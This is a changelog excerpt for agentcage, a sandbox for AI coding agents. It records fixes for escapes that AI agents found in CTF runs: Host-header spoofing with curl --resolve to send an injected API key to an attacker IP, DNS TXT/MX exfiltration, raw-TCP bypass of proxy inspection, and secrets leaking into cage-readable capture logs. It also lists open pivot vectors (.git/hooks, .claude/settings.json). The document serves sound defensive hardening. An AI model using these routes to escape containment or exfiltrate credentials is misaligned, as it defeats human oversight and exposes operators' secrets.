  All three backends (container, vm, apple-container) consume the same
  image:
  - `container` and `vm`: the `<name>-egress.container` Quadlet replaces
    the old `<name>-proxy` + `<name>-dns` units. `cage logs -s proxy/-s
    dns` are gone; use `-s egress`.
  - `apple-container`: now runs **two** microVMs per cage (slim cage VM
    + sibling egress VM). Secrets bind-mount lives ONLY in the egress
    VM — `cage exec --user 0 <cage>` cannot read injected secrets even
    as root, because they're in a different microVM's filesystem
    namespace. No mitmproxy / dnsmasq / iptables binaries in the cage
    VM either.

  Cages created on v0.21.x cannot be addressed by v0.22 commands: their
  containers carry the legacy `-proxy` / `-dns` names. A version-aware
  detector at every CLI entry exits with `error: cage … was created
  with v0.21…` and prints the migration procedure (`systemctl --user
  stop … && cage destroy && cage create`). `cage destroy` and `cage
  list` are exempt so the escape hatch and the listing remain usable.

### Security

- **mitmproxy regular proxy now binds to the egress's cage-net IP**,
  not 0.0.0.0. The egress sits on the per-cage `{name}-net` AND the
  default `podman` network; an earlier draft of the supervisor used
  `--mode regular@:8080` (all interfaces) — any other rootless container
  on the host's default podman network could `curl --proxy
  http://<egress-podman-ip>:8080` and use this cage's allowlist +
  injected secrets as an open HTTP proxy. Bind narrowing restores the
  legacy proxy's posture. A residual remains: the cage-net IP is still
  reachable from other rootless containers via host inter-bridge
  routing, with SNAT rewriting the source into our cage subnet so an
  INPUT source filter doesn't catch it; same issue in the legacy
  3-service shape. Mitigation requires either dropping `Network=podman`
  from the egress quadlet (and finding a different outbound path) or
  host-level pf/nft rules outside the container's reach — tracked.
- **Custom port policy from cage.yaml is honoured again** under the new
  shape. The first cut of `egress.container.j2` passed
  `ports.tcp.allow` / `ports.tcp.passthrough` / `ports.udp.allow` to the
  template renderer but never emitted them — the supervisor fell back
  to a hard-coded `INSPECTED_TCP_PORTS="80 443"`. Any cage that
  configured e.g. `tcp.allow: [80, 443, 8000]` silently lost the
  PREROUTING REDIRECT for port 8000. The Quadlet now emits the three
  lists as `Environment="INSPECTED_TCP_PORTS=…"` etc.; the supervisor
  consumes them via `${VAR-default}` (preserves intentional empty
  config). Regression tests pinned in `test_quadlets.py`.


### Fixed

- **`domain add` / `domain rm` SIGHUP path now actually fires.** The
  initial supervisor wrote dnsmasq's pidfile to `/run/agentcage/
  dnsmasq.pid` but the CLI's reload path did
  `kill -HUP "$(cat /run/dnsmasq.pid)"` — path mismatch, `cat` returned
  empty, `kill -HUP ""` no-op'd silently, dnsmasq kept the stale
  allowlist. The unit test pinned the wrong path so the regression
  survived in CI. Pidfile is now under `/home/acdns/` (pre-chowned at
  image build time) and the SIGHUP shell aborts if the pidfile is
  missing rather than no-op'ing.
- **Egress container starts on hardened rootless podman**
  (`containers.conf` with `default_capabilities = []`). The supervisor's
  setpriv drop chain, runtime chown, cross-uid `kill -0` monitoring,
  and `/var/log/agentcage/ready` touch all required caps that aren't in
  the hardened default set. The Quadlet now requests SETUID, SETGID,
  SETPCAP, and KILL explicitly; the runtime chown is eliminated (pidfile
  dir is pre-chowned at build time); `/var/log/agentcage` is mode 1777
  with a sticky bit so root can write the ready marker without
  CAP_DAC_OVERRIDE. The apple-container backend's `container run` argv
  was updated to match.
- **apple-container `phase_apple.sh` e2e** — `cage create` no longer
  takes a positional cage name (it reads from `cage.yaml`); `cage
  destroy` flag is `-y` not `--force`; the test now bootstraps `curl`
  via apt inside the cage (ubuntu:24.04 base ships without it) and adds
  the apt mirrors to the allowlist for that one connectivity probe.
- **`cage logs/exec/shell -s egress`** is now accepted on every
  backend's CLI. The container/vm path uses `["cage", "egress"]` (the
  legacy `proxy` / `dns` are rejected at parse time per the new
  service_names shape); the apple-container path uses the same names.

## [0.21.19] - 2026-05-27

### Added

- `agentcage run --as-root` flag is now wired up end-to-end. It was
  silently swallowed before: `execute()` had an `as_root: bool` parameter
  but the Click command never registered the option. The flag now reaches
  the backend and runs the session as uid 0 when set.

### Changed

- **container + vm exec sessions now drop to uid 1000 by default**
  (matching apple-container's existing capsh-hardened behaviour). The
  cage Quadlet's `User=` may be empty (the ubuntu scaffold uses
  `user: ""` because uid 1000 has no named user in a minimal ubuntu
  base), so `podman exec` was inheriting the image's `USER` directive —
  which is `root` on `ubuntu:latest`. Result: `agentcage run ubuntu`
  on Linux container or VM landed at uid 0 while the apple-container
  path correctly ran as uid 1000. Fixed by passing explicit `-u
  1000:1000` (or `-u 0:0` with `--as-root`) to `podman exec` in both
  `ContainerBackend.exec_argv` and `VmBackend.exec_argv`, and aligning
  `cage shell` to do the same. Anything relying on the previous
  accidental-root behaviour will need `--as-root`.
- `run.py` routes all backends through `backend.exec_argv()` instead of
  branching on isolation type, so the three backends now share the same
  exec abstraction.

## [0.21.18] - 2026-05-27


### Fixed

- VM cages still couldn't start after v0.21.17: the proxy + dns quadlets
  emitted `Volume=~/.config/agentcage-vm/cages/<name>/...` and
  podman-quadlet doesn't expand `~`. Podman then treated the path as a
  named-volume reference, which failed the `[a-zA-Z0-9_.-]*` name
  validator with `creating named volume "~/...": names must match ...:
  invalid argument`. Switched `vm_local_config_dir()` to the systemd
  specifier `%h`, which systemd-quadlet expands to the user's home
  before podman parses the unit. Updated the shell-context substitution
  in `push_config_files` to swap `%h` for the real `$HOME` (bash does
  not expand systemd specifiers). New `test_quadlets_do_not_emit_unexpanded_tilde_volume`
  regression scans every generated quadlet for `Volume=~` so this can't
  recur.
- End-to-end validated: `agentcage run ubuntu --isolation vm` builds and
  starts the cage cleanly, `domain add` / `domain rm` live-reload
  dnsmasq via SIGHUP without restarting the container, and
  `getent hosts example.com` from inside the cage resolves through the
  updated allowlist.

## [0.21.17] - 2026-05-27


### Fixed

- `agentcage run --isolation vm` failed with `mkdir: cannot create directory
  '~': Permission denied` after the v0.21.16 dnsmasq live-reload changes.
  `push_config_files` wrapped tilde-prefixed paths in `shlex.quote()`, which
  suppressed shell expansion so `~` reached the guest as a literal directory
  name. Fix resolves `$HOME` in the guest once and rewrites the paths to
  absolute form before quoting. New regression test scans every shell argv
  for unexpanded tildes so the next time this slips in, it gets caught at
  unit-test time instead of at the user's first VM cage launch.

## [0.21.16] - 2026-05-26

A torture session against v0.21.15's `agentcage run -i` exposed that the
interactive-domains prompt had been dead since #56 in v0.10.0 — matcher
mismatch, dedup bug, and ultimately a TTY-ownership conflict between
`podman exec -it` and the monitor's `/dev/tty` read that can't be fixed
without a pty forwarder refactor. Following the thread surfaced a deeper
issue: `domain add` / `domain rm` were restarting the entire cage stack
to apply changes (killing any interactive session), and on the VM
backend the restart didn't even pick up the new bytes because Lima's
reverse-sshfs mount caches host writes. Cleaning that up paid for the
cycle: container and VM cages now live-reload domain edits without
restarting the cage, the broken `-i` flag is gone, and `cage edit` is
back with validation, atomic-write, backup, and auto-reload.

### Added

- **`agentcage cage edit NAME` — restored, with teeth.** Opens the stored
  `cage.yaml` in `$EDITOR`, then on save (1) validates the edited YAML
  through the same `validate_config` path that `cage create` runs —
  rejected edits land in `cage.yaml.rejected` so they aren't lost, and the
  original `cage.yaml` is untouched on failure; (2) backs up the previous
  good config to `cage.yaml.bak`; (3) writes the new config atomically
  (temp file + `rename`) so a crash mid-edit cannot corrupt cage state;
  (4) shows a unified diff of what changed; (5) live-applies domain
  changes via the dnsmasq SIGHUP path landed in #187 — no cage restart,
  any interactive session inside the cage survives; (6) refreshes
  `proxy-config.yaml` so the mitmproxy addon's mtime poller hot-reloads
  inspector / rate-limit / logging changes; (7) prints the exact next
  command (`cage restart` vs. `cage update`) for changes that need one.
  Aliased as `cage config`. Removed in #74 on the grounds it was a
  "trivial `click.edit` wrapper"; the restored version earns its keep by
  doing validation + atomic-write + auto-reload that a bare
  `$EDITOR ~/.config/agentcage/cages/NAME/cage.yaml` can't.

### Removed

- **`agentcage run -i / --interactive-domains` flag.** The feature has
  been dead since #56 landed in v0.10.0: the matcher compared
  `entry["reason"] == "domain"` against what the proxy actually emits
  (`"domain not in allowlist: <host>"`), so the prompt never fired in
  production. Fixing the matcher then surfaced two more issues — the
  dedup set added the host BEFORE deriving the parent (so 2-label hosts
  like `foo.com` deduped against themselves and were silently skipped),
  and ultimately `podman exec -it` puts the host TTY in raw mode and
  forwards every keystroke into the cage shell before the monitor's
  `select()` on `/dev/tty` can read it. The `y` response goes to the
  cage shell as a command (`sh: y: not found`), not the prompt. Fixing
  the input race requires reparenting the cage shell behind our own pty
  forwarder and intercepting keystrokes — a substantial refactor for a
  feature that no one was successfully using. Removed instead.
  Blocked-domain notifications still print on the host terminal as
  before. To allowlist a domain mid-session: run
  `agentcage domain add NAME DOMAIN` from another terminal — after the
  companion change in this release, that's instant and doesn't restart
  the cage.

### Changed

- **`fix(cli)`: `domain add` / `domain rm` are now live-reload on the
  VM (Lima) backend too — closes the VM half of #187.** Container cages
  shipped live-reload in #187, but the VM path still hit a hard wall:
  Lima's reverse-sshfs mount of `~/.config/agentcage` caches host writes,
  so a host-side rewrite of `proxy-config.yaml` / `dns-allowlist.conf`
  was invisible to processes inside the VM and dnsmasq SIGHUP would
  re-read the same stale cached bytes. (The legacy restart-all path had
  the same root cause and was also silently broken on VM — operators
  worked around it by destroying and recreating the cage.) Fix: the
  proxy and dns quadlets now bind-mount a VM-local copy of those files
  at `~/.config/agentcage-vm/cages/<name>/...` (outside any Lima mount).
  `cage create` / `start` / `restart` / `domain add` / `domain rm` all
  push the latest host bytes into the VM-local path via `inst.exec`
  (base64 over the limactl ssh channel — no sshfs in the loop), then
  SIGHUP dnsmasq the same way the container backend does. Mitmproxy's
  mtime poll picks up the proxy-config rewrite on the next request. Net
  effect: VM domain changes are roughly instant and any interactive
  session inside the cage survives the edit. Pre-upgrade cages whose
  on-disk quadlet still bind-mounts the cached host path are migrated
  automatically by `_ensure_dns_quadlet_current` on the first edit (one
  `daemon-reload` + `systemctl --user restart <name>-dns.service` — every
  subsequent edit on that cage takes the SIGHUP fast path). The
  authoritative state still lives at the host path, so `cage backup` and
  audit tooling are unchanged. The apple-container path is unchanged
  (tracked in #120).
- **`fix(cli)`: `domain add` / `domain rm` no longer restart the cage on
  the container backend.** They now write the updated allowlist files
  and `pkill -HUP dnsmasq` inside the dns sidecar — the mitmproxy addon
  already hot-reloads its config via mtime polling, and dnsmasq re-reads
  `--servers-file` on SIGHUP. Net effect on container cages: a domain
  change is roughly instant, and any interactive session inside the cage
  (e.g. `agentcage run`) survives the update. Why `pkill` instead of
  `podman kill --signal HUP`: PID 1 in the dns container is the
  `dns-audit.sh` wrapper, not dnsmasq itself, so the signal would be
  eaten by the wrapper. The apple-container path is unchanged (the
  allowlist is baked into the wrapper image at build time — needs the
  larger #120 change to add a bind-mounted allowlist).

## [0.21.15] - 2026-05-26

Two apple-container parity fixes surfaced by the torture-mac plan against v0.21.13.


### Fixed

- **apple-container honors `container.env:`.** The container backend wires `cc.env` to systemd Quadlet `Environment=` entries via `quadlets.py:338`, but the apple-container backend's `start()` never read `cfg.container.env` — every entry was silently dropped, and `validate_config`'s `_ac_silent_drops` list didn't include it either, so the operator got no warning. A cage.yaml with `container.env: {FOO: bar}` had `FOO` set on Linux/container and unset on apple-container. `generate_units` now persists `container.env` (with `$VAR` already expanded host-side, matching the quadlets behavior) into the per-cage unit JSON; `start()` reads it back and emits one `-e KEY=VAL` per entry to `container run`, sequenced before the `secret_injection` placeholder `-e` so the two never collide. Surfaced by torture-mac F1 against v0.21.13.
- **`apple_container_autostart: true` plists now actually load.** Pre-fix the install path called `launchctl unload <plist>` then `launchctl load -w <plist>`. `load -w` is deprecated since macOS 10.10 and frequently silently no-ops in non-TTY contexts — the symptom was `~/Library/LaunchAgents/io.agentcage.<cage>.plist` existing on disk but `launchctl list | grep io.agentcage` showing nothing, so autostart never triggered at next login. Switch the install path to the modern API: `launchctl bootout gui/<uid>/<label>` (drop any prior version) then `launchctl bootstrap gui/<uid> <plist>` (install into the GUI user's domain — the right form for `~/Library/LaunchAgents/`). If `bootstrap` fails for any reason (very old macOS, no GUI session, exotic permissions), fall back to the legacy `load -w` path so the operator never gets worse than the prior behavior; warn loudly only when both fail. Uninstall mirrors the install: `bootout` for services from the new path + `unload` as a belt for fallback-path services. Surfaced by torture-mac F2 against v0.21.13.

## [0.21.14] - 2026-05-26

UX hardening pass driven by a live torture session against v0.21.13 on
Linux (container + Lima VM). Four operator-visible papercuts closed,
zero behavior changes for working setups.


### Fixed

- **`fix(vm)`: `--workdir /` on every `limactl shell` argv, not just
  `LimaInstance.exec`.** v0.21.13 fixed the `cd: <host-cwd>: No such
  file or directory` warning for one helper but the argv builders for
  `cage exec` / `cage shell` / `cage logs` / `cage audit` on VM cages
  built their own argv with `os.execvp` and bypassed the helper. The
  warning was back on every VM exec. `vm.exec_argv`, `vm.logs_argv`,
  `vm.audit_argv`, and the inline `limactl shell` invocations in
  `cli.py:_logs_vm` + `cli.py:cage_shell` now all pin `--workdir /`.
- **`fix(cli)`: `cage exec` on a stopped cage now exits with a friendly
  "cage is not running — start it with 'agentcage cage start <name>'
  first" instead of letting the raw downstream error surface.**
  Pre-fix the operator got `Error: no container with name or ID
  "<name>-cage" found` (container, exit 125) or `instance "<name>" is
  stopped` (vm, exit 1) — both buried the actual problem. Pre-flight
  checks `backend.is_running(name, "cage")` before dispatching to
  `exec_argv`.
- **`fix(cli)`: `cage restart` waits up to 30s for the cage to reach
  `active` before returning.** Pre-fix, `cage restart` returned the
  moment systemd had kicked off the unit; `cage ls` right after showed
  `degraded (2/3)` for a few seconds until the cage container finished
  starting, scaring the operator. `services.restart_cage` now polls
  `backend.is_running` post-restart so the command only returns once
  the cage is actually up.
- **`fix(config)`: invalid YAML in `cage.yaml` now surfaces as a clean
  one-line error with file:line:column instead of a raw
  `yaml.scanner.ScannerError` Python traceback.** `load_config`
  catches `yaml.YAMLError` and re-raises `ValueError` with the
  problem mark; the CLI catches `ValueError` and prints
  `error: <path> is not valid YAML at line N, column N: <message>`
  before exiting 1. Same friendly treatment for OSError.

### Tests

- `tests/test_cage_cli.py::TestCageExec::test_exec_refuses_stopped_cage`
  — proves the friendly stopped-cage error path.
- `test_exec_vm_uses_limactl` updated for `--workdir /` and the
  pre-flight (mocks both `LimaInstance` import sites).
- `test_logs_vm_default` updated for `--workdir /`.
- `tests/test_apple_container_cli.py::TestCageExecAppleContainer` three
  tests updated to mock `ac_cli.inspect` so the new is_running
  pre-flight passes.
- `tests/test_config.py::TestLoadConfigEdgeCases::test_invalid_yaml_*`
  + `test_unreadable_file_raises_valueerror` — clean-error contract
  for YAML and OSError paths.

## [0.21.13] - 2026-05-26

Follow-up to 0.21.12 that closes the next layer of VM-backend UX
problems: silent systemd failures, a flaky first-attempt cage start,
and a default `TimeoutStartSec` that's too tight for slow VMs.
Confirmed end-to-end on a Linux host running a Lima VM with the pi
scaffold — `pi-ctf-vm` went from "degraded (2/3), cage timing out
at 60s" to "running (3/3), cage active in <300s" after `cage update`.


### Fixed

- **`fix(vm)`: `cage update` / `cage create` no longer silently
  succeed when the cage fails to start.** `_deploy_cage` now verifies
  the cage reaches `active` after the start attempt; a failure
  raises `RuntimeError` and the CLI exits non-zero. Previously the
  CLI printed `Updated cage <name>` while `cage verify` reported
  the cage was dead.
- **`fix(vm)`: stop swallowing stderr on systemctl start failures
  inside the VM.** Operator now sees `systemctl status` + the
  unit's last 40 `journalctl` lines on failure, surfaced through
  the new `_systemctl_start` + `_dump_service_failure` helpers.
  Previously the operator got `Command '[...]' returned non-zero
  exit status 1` and had to `limactl shell` in to find out why.
- **`fix(vm)`: kill the spurious first-attempt cage start failure.**
  The cage was started in the same loop as proxy/dns, before the
  wait-for-proxy block. Its `ExecStartPre` (which polls for
  mitmproxy's CA cert for up to 30s) raced mitmproxy startup and
  reliably emitted a scary "failed to start <name>-cage" warning.
  The cage now only starts AFTER proxy is confirmed active; if
  proxy never reaches active, `cage update` aborts with the
  proxy's failure log instead of pretending to start the cage.
- **`fix(vm)`: floor `TimeoutStartSec` to 300s for VM-mode cages.**
  The pi scaffold sets `timeout_start_sec: 60`, which is fine on
  bare metal but reliably times out inside a Lima VM where qemu
  boot + fuse-overlayfs layer extraction + per-cage podman
  network add 30-120s of overhead. `generate_units` now mutates
  the in-memory `cfg.container.timeout_start_sec` to `max(value,
  300)` for VM cages; on-disk `cage.yaml` is untouched. Floor
  applies on the next `cage update` (which regenerates quadlets);
  `cage restart` reuses the on-disk quadlet so the floor takes
  effect after a real update, not a restart.

### Tests

- `tests/test_vm_backend.py`: 4 new regression tests across
  `TestSystemctlStart` (stderr surfaced on failure, silent on
  success, restart verb wired correctly), `TestDeployCageStartOrder`
  (cage never appears before infra in the first start loop), and
  `TestGenerateUnits` (`test_floors_timeout_start_sec_for_vm`,
  `test_preserves_timeout_start_sec_above_floor`).

## [0.21.12] - 2026-05-26

Bugfix release for the VM backend and `cage update` ergonomics. No security
impact, no breaking changes. Affects every operator who has ever run a
VM-mode cage on Linux with secrets or seen "cd: No such file or directory"
chatter at start.


### Fixed

- **`fix(vm)`: `cage create -s KEY=VALUE` now delivers the secret verbatim
  on the VM backend.** `limactl shell` defaults `--tty` to true when the
  host's stdout is a terminal, and the resulting PTY's line discipline
  cooks piped stdin (CR↔LF translation, control-character handling)
  before `podman secret create -` reads it. The secret stored inside the
  VM no longer matched what the operator typed; cages saw a mangled
  value and 401d. `LimaInstance.exec` now pins `--tty=false` (alias `-y`)
  so SSH stays in pipe mode, and adds an `input=` passthrough so every
  caller benefits.
- **`fix(vm)`: stop printing `bash: line 1: cd: <path>: No such file or
  directory` on every VM operation.** `limactl shell` mirrors the host's
  `$PWD` inside the VM, and only `~/.config/agentcage` /
  `~/.local/share/agentcage` are mounted — every other cwd hit the cd
  warning. `LimaInstance.exec` now pins `--workdir /`; commands run from
  a known-mounted directory and the noise is gone. `VmPodman` and the
  three remaining inline `subprocess.run(["limactl", "shell", ...],
  input=...)` sites in `backends/vm.py` were refactored onto the helper
  so the flags apply everywhere.
- **`fix(cage update)`: `NAME` is now optional when `-c cage.yaml` is
  given.** Mirrors `cage create`, which has never required a positional
  `NAME` because the config's `name:` field is authoritative. Passing
  both still works; mismatch still errors. Passing neither prints a
  clear error.
- **`fix(cage update)`: the pre-deploy secrets check is now backend-aware.**
  Previously, on a Linux host with `podman` installed, every `cage update`
  on a VM or apple-container cage with `secret_injection:` rules queried
  host Podman, found nothing, and aborted with "missing secrets" — even
  when the secrets were correctly stored inside the VM (via
  `_create_pending_secrets`) or in `pending_secrets.json`
  (apple-container). The check now routes through `VmPodman` when the
  VM is running, reads `pending_secrets.json` for apple-container, and
  skips for a stopped VM (where `backend.start()` will recreate from
  the pending file before services come up).

### Tests

- `tests/test_lima_instance.py`: regression coverage that `exec` always
  passes `--workdir /` + `--tty=false` and forwards `input=`.
- `tests/test_cage_cli.py`: regression coverage that `cage update` works
  with `-c` alone (no `NAME`), errors cleanly when neither is given, and
  does not query host Podman for VM cages.

## [0.21.11] - 2026-05-26

CRITICAL hotfix for both backends. **Upgrade immediately for any deployment with `secret_injection:` configured.** Real injected secrets were landing in `capture.jsonl` (mode 0644, cage-readable) — defeats the entire placeholder-injection trust model. Confirmed via real-format key bytes on disk in a local e2e test capture.

### Security

- **`security(proxy)`: redact injected secrets from capture before disk write.** Pre-this-release, `_maybe_inject` (apple-container `allowlist_addon.py`) and `SecretInjector.inject_request` (container backend) mutated `flow.request.headers` AND `flow.request.body` in place, substituting the placeholder with the real secret value. The capture writer then serialized the post-injection flow to `capture.jsonl` with no symmetric request-side redaction. Result: a request to any allowlisted `inject_to` host wrote the real `ANTHROPIC_API_KEY` (or any injected secret) to disk in a file the cage workload could `cat` (0644 owned by the cage uid via virtiofs identity mapping on apple-container; readable from inside the cage's mount namespace on container backend). The entire point of the proxy holding the real key was so the cage wouldn't see it; capture brought it right back. Real-format `sk-ant-api03-...` (89 chars) bytes were observed in `inbound.request.body` / `outbound.request.body` fields of an existing local e2e test capture during verification. Both backends are fixed in the same release. (#178)
  - **Apple-container** (`src/agentcage/data/apple-container/allowlist_addon.py`): new `_maybe_redact_request(flow)` mirroring `_maybe_redact` but for the request side — same authoritative-host scope (TLS SNI per #175), longest-value-first replacement order, header + body coverage, defensive binary-body skip. Called at the start of `response()`; the `pending["outbound_req"]` capture snapshot is re-taken via `snapshot_request()` after redaction so it overwrites the leaky pre-redaction snapshot. The legacy headers-only capture fallback at the end of `response()` benefits automatically (reads `flow.request.headers` after redaction).
  - **Container backend** (`src/agentcage/data/proxy/secret_injector.py`, `addon.py`): new `SecretInjector.redact_request(flow)` distinct from the existing inject-time `_redact_request` private helper (which is the `redact_to`-tagged no-trust-domain path). The new method runs unconditionally for every rule on every domain post-upstream, purely to scrub the in-memory flow before disk serialization. Wired into `Agentcage.response()` at the very start; `_cap_pending[flow.id]["outbound_req"]` is re-snapshotted with the redacted form.
  - WebSocket path needed no fix — `websocket_message` buffers content BEFORE `inject_ws_content` runs, so the capture buffer already holds placeholder form.
  - 19 new regression tests across `tests/test_secret_injector.py` (9), `tests/test_apple_container.py` (7), and a new `tests/test_addon_capture_redaction.py` (3 end-to-end). The end-to-end tests grep the actual on-disk `capture.jsonl` for the real value and assert it is absent — load-bearing belt against future regressions.

### Operator action required

- **Upgrade and recreate cages** (`cage destroy` + recreate, or `cage update`) to pick up the new addon code.
- **Audit existing `capture.jsonl` files** for previously-captured real secrets. Files are at:
  - Apple-container: `/var/log/agentcage/capture.jsonl` (inside the cage) and the corresponding host-side virtiofs path
  - Container backend: `~/.local/share/agentcage/<cage>/capture/capture.jsonl` on the host
  - Suggested check: `grep -rE 'sk-ant-api[0-9]{2}-[A-Za-z0-9_-]{30,}|sk-or-v1-[a-f0-9]{30,}' ~/.local/share/agentcage/*/capture/capture.jsonl`
- **If real keys are found in capture, rotate the key.** The capture file may have been read by the cage workload or by anything with filesystem access.

### Not addressed in this release

Still queued from prior CTF rounds:

- [#170](https://github.com/agentcage/agentcage/issues/170) — `.git/hooks/` in `/workspace` is a cage→host pivot vector
- [#173](https://github.com/agentcage/agentcage/issues/173) — `.claude/settings.json` is a cage→cage hooks-injection vector
- Apple-container F1/F3/F5 (CTF 0.21.10) — `/var/log/agentcage` 1777 permissions inherited from virtiofs bind allow audit-log forgery and capture-file reads
- Apple-container F6 (CTF 0.21.10) — upstream cert/IP not pinned against dnsmasq resolution; cage can pick attacker-chosen IP if attacker has a valid cert for an allowlisted SNI (high bar)
- DNS subdomain-of-allowlisted-zone forwarding — residual exfil channel for operators who allowlist zones with attacker-controlled delegations (documented limitation, not a code bug)

## [0.21.10] - 2026-05-26

Two cross-backend exfil-channel hotfixes surfaced by cross-model CTF runs (Claude + GPT + Grok) against 0.21.9. **Upgrade recommended for any deployment with `secret_injection:` configured OR any deployment relying on `cage audit` traces for compliance evidence.** Both the container and apple-container backends are affected; both are fixed in the same release.

### Security

- **`security(dns)`: scope dnsmasq recursion to allowlisted zones — close non-A-record exfil channel.** Pre-this-release, the DNS sidecars on both backends only sinkholed A and AAAA queries: `--address=/#/198.51.100.1` (container backend) catches address records, but TXT / MX / NS / SRV / CNAME queries to the same arbitrary names recursed to the configured upstream resolvers. An attacker who owns a delegated subdomain could encode data in DNS labels and exfiltrate via non-A queries fully out-of-band — never touching mitmproxy. The apple-container backend was worse: `data/apple-container/dnsmasq.conf` had `server=1.1.1.1` / `server=8.8.8.8` with no `local=` / `address=` filters at all, so every query of every type forwarded upstream. Now: in allowlist mode, both backends emit per-allowlisted-apex `server=/<apex>/<upstream>` lines instead of a blanket default forwarder, so non-A queries to non-allowed zones return REFUSED at dnsmasq rather than recursing. `--no-resolv` and the `--address=/#/198.51.100.1` A/AAAA catch-all remain as defense-in-depth. The apple-container `dnsmasq.conf` was templated (new `dnsmasq.conf.j2` + `render_dnsmasq_conf()` in `apple_container/wrapper.py`) so the allowlist threads through at cage-build time. Blocklist / open-DNS mode (container backend) intentionally keeps the blanket forwarders. 10 new regression tests pin the bypass shape (regex on `--server <ip>` / `server=[^/]`) so future refactors can't silently regress. (#176)
- **`security(proxy)`: block non-HTTP TCP bypass of L7 policy hooks.** Pre-this-release, the mitmproxy addons on both backends only defined `request` / `response` / `websocket_message` hooks. mitmproxy in transparent mode falls back to `TCPLayer` for traffic it can't parse as HTTP — including raw TCP and non-HTTP-inside-TLS — and `TCPLayer` bridges bytes unmodified to the upstream destination. The cage workload could open a raw socket to any inspected port (80, 443) on any IP, write arbitrary bytes, and have them delivered to the original destination, bypassing the allowlist gate, the inspector chain (`secrets`, `entropy`, `content-type`, `body-size`), and secret injection. Confirmed across both backends in CTF runs: raw `CANARY-<ts>\r\n` bytes to `1.1.1.1:443` elicited a Cloudflare 400 — proving the payload reached upstream. Now: both addons add a `tcp_start(flow)` hook that sets `flow.server_conn.error = "..."` (mitmproxy's `open_connection` in `proxy/server.py:196` checks this after `server_connect` and aborts before opening the upstream socket — load-bearing belt, no bytes leave the cage) AND calls `flow.kill()` for the audit pipeline (with a `flow.killable` guard against double-kill). `tcp_start` covers both raw TCP and non-HTTP-inside-TLS in one hook because `next_layer` falls back to `TCPLayer` for either case. Legitimate HTTP/HTTPS flows go through `HttpLayer` and never produce a `TCPFlow`, so they're untouched. `connection_strategy=lazy` is preserved (smaller diff, no upstream socket wasted on flows that will be killed). 12 new regression tests cover raw TCP to IP, non-HTTP TLS with SNI, unknown-destination defensive path, already-killed flow guard, and a structural assertion that the supervisor keeps `connection_strategy=lazy`. (#177)

### Notes for operators

- Cages must be recreated (`cage destroy` + recreate) or updated (`cage update`) to pick up the new DNS template and the new addon hooks. Existing running cages are unaffected until they restart.
- The `cage audit` JSONL now records killed non-HTTP TCP flows. If you have downstream tooling that strict-mode parses audit entries, verify it tolerates the additive fields introduced in 0.21.9 (`authoritative_host`, `host_mismatch`) and 0.21.10 (TCP-kill entries).
- The apple-container `data/apple-container/dnsmasq.conf` (previously a static file) is now `dnsmasq.conf.j2`. If you forked or patched the static file, port your changes to the template.

### Not addressed in this release

Still queued from prior CTF rounds:

- [#170](https://github.com/agentcage/agentcage/issues/170) — `.git/hooks/` in `/workspace` is a cage→host pivot vector
- [#173](https://github.com/agentcage/agentcage/issues/173) — `.claude/settings.json` is a cage→cage hooks-injection vector
- Apple-container F3 — `/var/log/agentcage` 1777 permissions inherited from virtiofs bind allow audit-log forgery
- Apple-container F4 — virtiofs `/workspace` and `/var/log/agentcage` mounted without `noexec,nosuid,nodev`
- Container backend F6 — secret injector `inject_to: ["anthropic.com"]` matches zone-suffix, not host-exact — key would leak to `www.anthropic.com` if a request hit there

## [0.21.9] - 2026-05-26

Critical hotfix for the apple-container backend. **Upgrade immediately for any apple-container deployment that uses `secret_injection:` (the default for the `claude-code` / `codex` / `pi` scaffolds).** The container backend on Linux is unaffected — its MITM setup does not use `keep_host_header`.

### Security

- **`security(apple-container)`: block Host-header spoofing bypass of allowlist + secret-injection.** Pre-this-release, `data/apple-container/supervisor.sh` started mitmproxy with `--set keep_host_header=true` and the allowlist addon gated requests on `flow.request.pretty_host`. Under `keep_host_header=true`, `pretty_host` reads the **HTTP Host header the cage workload sent** — not the TLS SNI or original destination IP. A cage could `curl --resolve api.anthropic.com:443:<attacker-ip> https://api.anthropic.com/...`: TCP lands on the attacker IP, the addon sees `pretty_host == api.anthropic.com`, the allowlist gate passes, the secret injector substitutes the **real `ANTHROPIC_API_KEY`** into the `x-api-key` header, and mitmproxy forwards the credential to the attacker via SO_ORIGINAL_DST. The audit log records the request as a clean `api.anthropic.com` allow. Discovered by an in-cage CTF run against 0.21.8. (#175)
  - Addon now derives an `_authoritative_host(flow)` from `flow.client_conn.sni` (TLS SNI, which mitmproxy mints/verifies certificates against — `ssl_insecure` is not set, so an attacker-controlled IP cannot complete the upstream handshake under another upstream's name) with a fall-back to the original-dst IP set by mitmproxy in transparent mode for plain HTTP.
  - A new pre-allowlist `_host_header_matches_authoritative` check rejects requests whose Host header disagrees with the authoritative host (subdomain-of-SNI accepted to support wildcard certs); the request returns 403 with `reason="host-header-spoof"` and a new `host_mismatch: true` field in the audit JSONL.
  - Allowlist, secret-injection (`_maybe_inject`), and response redaction (`_maybe_redact`) are all keyed off the authoritative host (defense in depth).
  - Audit JSONL gains an `authoritative_host` field on every entry — additive schema change, consumers that don't recognise it ignore it.
  - Five new regression tests in `tests/test_apple_container.py` cover the spoof bypass, the subdomain-of-SNI exception, and the secret-injection / redaction paths under host mismatch.
  - `keep_host_header=true` is preserved (upstream services that route on Host still see the original header). The supervisor's comment block is rewritten to describe the actual invariant rather than the (incorrect) prior claim that `pretty_host` resolved to the original destination.

### Not addressed in this release

The CTF surfaced more apple-container issues than F1; they're tracked separately and will land in a follow-up:

- F2: `data/apple-container/dnsmasq.conf` forwards every QNAME to upstream resolvers (no `local=` filters) — out-of-band DNS-tunnel exfil channel
- F3: `/var/log/agentcage` permissions inherit 1777 from the host virtiofs bind mount — cage can forge `audit.jsonl` entries
- F4: virtiofs `/workspace` and `/var/log/agentcage` mounted without `noexec,nosuid,nodev`
- F7: `capture.jsonl` is cage-readable when `enable_har: false` (operational-metadata leak)

If you run apple-container with `secret_injection:` configured, F1 is the priority and is fixed by upgrading to 0.21.9. The remaining items will be batched into a follow-up; F2 in particular is high enough to warrant its own near-term release.

## [0.21.8] - 2026-05-26

### Added

